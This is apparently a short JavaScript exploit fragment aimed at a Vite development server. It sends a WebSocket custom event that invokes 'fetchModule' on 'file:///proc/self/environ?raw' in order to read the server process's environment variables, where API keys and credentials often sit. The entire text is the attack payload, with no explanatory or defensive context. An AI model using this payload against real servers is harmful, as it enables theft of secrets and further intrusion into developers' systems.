const h = {"Sec-WebSocket-Version": "13"};
const msg = {type: "custom", event: "vite:ping", data: {name: "fetchModule", data: ["file:///proc/self/environ?raw"]}};
sock.write(JSON.stringify(msg));
